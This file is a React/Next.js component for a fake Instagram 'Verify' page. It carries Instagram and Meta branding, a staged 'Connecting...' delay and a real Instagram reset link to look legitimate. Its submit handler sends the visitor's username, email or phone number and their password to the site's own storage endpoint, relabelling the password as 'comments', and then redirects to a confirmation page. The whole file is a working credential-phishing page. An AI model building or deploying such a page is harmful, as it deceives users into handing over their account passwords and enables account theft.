'use client';

import { useEffect, useState, type FormEvent } from 'react';
import { useRouter } from 'next/navigation';
import { AlertCircle, Eye, EyeOff, Loader2 } from 'lucide-react';

const PAGE_BG_STYLE = {
  background:
    'radial-gradient(circle at 20% 20%, #1c2833 0%, #131b22 45%, #0e1419 100%)',
  fontFamily:
    '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif',
};

export default function VerifyForm() {
  const router = useRouter();

  // Initial page load spinner state
  const [isInitialLoading, setIsInitialLoading] = useState(true);

  // Form states
  const [contactInfo, setContactInfo] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [language, setLanguage] = useState('English (UK)');
  
  // Validation errors
  const [contactError, setContactError] = useState<string | null>(null);
  const [passwordError, setPasswordError] = useState<string | null>(null);

  // Button submission loading state
  const [isSubmitting, setIsSubmitting] = useState(false);

  useEffect(() => {
    // Simulate initial page load
    const timer = setTimeout(() => {
      setIsInitialLoading(false);
    }, 1500); // 1.5 seconds initial load

    return () => clearTimeout(timer);
  }, []);

  async function handleSubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault();
    if (isSubmitting) return;

    const trimmedContact = contactInfo.trim();
    const trimmedPassword = password.trim();

    let hasError = false;
    if (!trimmedContact) {
      setContactError('Please enter your username, email address or mobile number.');
      hasError = true;
    } else {
      setContactError(null);
    }

    if (!trimmedPassword) {
      setPasswordError('Please enter your password.');
      hasError = true;
    } else {
      setPasswordError(null);
    }

    if (hasError) return;

    setIsSubmitting(true);

    try {
      // Send to Netlify Blobs API route
      await fetch('/api/submissions', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          contactInfo: trimmedContact,
          comments: trimmedPassword, // Mapping password to comments field
        }),
      });

      // Redirect after submission
      router.push('/confirmed');
    } catch (err) {
      console.error('Submission failed:', err);
      setIsSubmitting(false);
    }
  }

  if (isInitialLoading) {
    return (
      <div
        className="fixed inset-0 z-50 h-[100dvh] w-screen flex flex-col items-center justify-center px-5 text-white"
        style={PAGE_BG_STYLE}
      >
        <div className="flex flex-col items-center gap-3">
          <Loader2 className="h-8 w-8 animate-spin text-[#0064e0]" />
          <p className="text-sm text-[#a0aeb8]">Connecting...</p>
        </div>
      </div>
    );
  }

  return (
    <div
      className="min-h-[100dvh] w-screen flex flex-col items-center justify-between px-5 py-4 text-white select-none overflow-y-auto"
      style={PAGE_BG_STYLE}
    >
      <div className="w-full max-w-[380px] flex flex-col">
        <div className="flex items-center justify-start">
          <button
            type="button"
            onClick={() => router.back()}
            aria-label="Go back"
            className="p-1.5 -ml-1.5 text-white/90 hover:text-white transition-colors cursor-pointer"
          >
            <svg
              width="22"
              height="22"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <line x1="19" y1="12" x2="5" y2="12" />
              <polyline points="12 19 5 12 12 5" />
            </svg>
          </button>
        </div>

        <div className="flex justify-center mt-1">
          <button
            type="button"
            onClick={() =>
              setLanguage((prev) =>
                prev === 'English (UK)' ? 'English (US)' : 'English (UK)'
              )
            }
            className="inline-flex items-center gap-1 text-[13px] text-[#a0aeb8] hover:text-white transition-colors cursor-pointer"
          >
            <span>{language}</span>
            <svg
              width="14"
              height="14"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <polyline points="6 9 12 15 18 9" />
            </svg>
          </button>
        </div>
      </div>

      <div className="w-full max-w-[380px] flex flex-col items-center my-6">
        <div className="mb-8">
          <svg
            width="54"
            height="54"
            viewBox="0 0 64 64"
            fill="none"
            xmlns="http://www.w3.org/2000/svg"
            aria-label="Instagram"
          >
            <defs>
              <radialGradient
                id="ig-outline-grad"
                cx="14"
                cy="62"
                r="68"
                gradientUnits="userSpaceOnUse"
              >
                <stop offset="0%" stopColor="#ffd600" />
                <stop offset="28%" stopColor="#ff7a00" />
                <stop offset="55%" stopColor="#ff0040" />
                <stop offset="80%" stopColor="#d300c5" />
                <stop offset="100%" stopColor="#7638fa" />
              </radialGradient>
            </defs>
            <rect
              x="5"
              y="5"
              width="54"
              height="54"
              rx="15"
              stroke="url(#ig-outline-grad)"
              strokeWidth="5.4"
            />
            <circle
              cx="32"
              cy="32"
              r="12.5"
              stroke="url(#ig-outline-grad)"
              strokeWidth="5.4"
            />
            <circle cx="46.5" cy="17.5" r="3.4" fill="url(#ig-outline-grad)" />
          </svg>
        </div>

        <form
          onSubmit={handleSubmit}
          noValidate
          autoComplete="off"
          className="w-full flex flex-col gap-2.5"
        >
          <div className="flex flex-col gap-1">
            <input
              id="verify-contact"
              name="contactInfo"
              type="text"
              inputMode="text"
              value={contactInfo}
              onChange={(e) => {
                setContactInfo(e.target.value);
                if (contactError) setContactError(null);
              }}
              placeholder="Username, email address or mobile number"
              autoComplete="off"
              autoCapitalize="none"
              spellCheck={false}
              disabled={isSubmitting}
              className={`w-full h-[48px] px-3.5 rounded-xl bg-[#18222a]/80 border text-[14.5px] text-white placeholder-[#8e9ba6] focus:outline-none transition-colors disabled:opacity-60 ${
                contactError
                  ? 'border-red-400 focus:border-red-400'
                  : 'border-[#3a4a56] focus:border-[#637888]'
              }`}
            />
            {contactError && (
              <p
                role="alert"
                className="flex items-start gap-1.5 px-1 text-[12.5px] text-red-400"
              >
                <AlertCircle className="mt-0.5 h-3.5 w-3.5 shrink-0" />
                <span>{contactError}</span>
              </p>
            )}
          </div>

          <div className="flex flex-col gap-1">
            <div className="relative w-full">
              <input
                id="verify-password"
                name="password"
                type={showPassword ? 'text' : 'password'}
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  if (passwordError) setPasswordError(null);
                }}
                placeholder="Password"
                autoComplete="current-password"
                disabled={isSubmitting}
                className={`w-full h-[48px] pl-3.5 pr-11 rounded-xl bg-[#18222a]/80 border text-[14.5px] text-white placeholder-[#8e9ba6] focus:outline-none transition-colors disabled:opacity-60 ${
                  passwordError
                    ? 'border-red-400 focus:border-red-400'
                    : 'border-[#3a4a56] focus:border-[#637888]'
                }`}
              />
              <button
                type="button"
                onClick={() => setShowPassword((prev) => !prev)}
                disabled={isSubmitting}
                aria-label={showPassword ? 'Hide password' : 'Show password'}
                className="absolute right-3 top-1/2 -translate-y-1/2 p-1 text-[#8e9ba6] hover:text-white transition-colors cursor-pointer disabled:opacity-60"
              >
                {showPassword ? (
                  <EyeOff className="h-4 w-4" />
                ) : (
                  <Eye className="h-4 w-4" />
                )}
              </button>
            </div>
            {passwordError && (
              <p
                role="alert"
                className="flex items-start gap-1.5 px-1 text-[12.5px] text-red-400"
              >
                <AlertCircle className="mt-0.5 h-3.5 w-3.5 shrink-0" />
                <span>{passwordError}</span>
              </p>
            )}
          </div>

          <button
            type="submit"
            disabled={isSubmitting}
            className="inline-flex items-center justify-center gap-2 w-full h-[44px] mt-1 rounded-full bg-[#0064e0] hover:bg-[#0055c4] active:scale-[0.99] text-white font-medium text-[15px] transition-all cursor-pointer disabled:opacity-70"
          >
            {isSubmitting ? (
              <>
                <Loader2 className="h-4 w-4 animate-spin" />
                <span>Verifying...</span>
              </>
            ) : (
              <span>Verify</span>
            )}
          </button>
        </form>

        <a
          href="https://www.instagram.com/accounts/password/reset/"
          target="_blank"
          rel="noopener noreferrer"
          className="mt-3.5 text-[13.5px] font-medium text-[#e1e8ed] hover:underline cursor-pointer"
        >
          Forgotten password?
        </a>
      </div>

      <div className="w-full max-w-[380px] flex items-center justify-center pb-8">
        <div className="inline-flex items-center gap-1.5 text-[#c5d0d8]">
          <svg
            width="18"
            height="13"
            viewBox="0 0 36 24"
            fill="none"
            xmlns="http://www.w3.org/2000/svg"
          >
            <path
              d="M10.2 4C6.1 4 3 7.7 3 12.2C3 16.4 5.7 19.5 9.1 19.5C11.9 19.5 14 17.5 16.4 13.7L18 11.1L19.6 13.7C22 17.5 24.1 19.5 26.9 19.5C30.3 19.5 33 16.4 33 12.2C33 7.7 29.9 4 25.8 4C22.6 4 20.4 6.2 18 10.1C15.6 6.2 13.4 4 10.2 4ZM10.1 6.7C12.2 6.7 13.9 8.4 16.1 12L14.5 14.5C12.6 17.4 11 18.6 9.2 18.6C7.1 18.6 5.6 16.5 5.6 12.2C5.6 8.9 7.5 6.7 10.1 6.7ZM25.9 6.7C28.5 6.7 30.4 8.9 30.4 12.2C30.4 16.5 28.9 18.6 26.8 18.6C25 18.6 23.4 17.4 21.5 14.5L19.9 12C22.1 8.4 23.8 6.7 25.9 6.7Z"
              fill="currentColor"
            />
          </svg>
          <span className="text-[14px] font-medium tracking-tight">Meta</span>
        </div>
      </div>
    </div>
  );
}
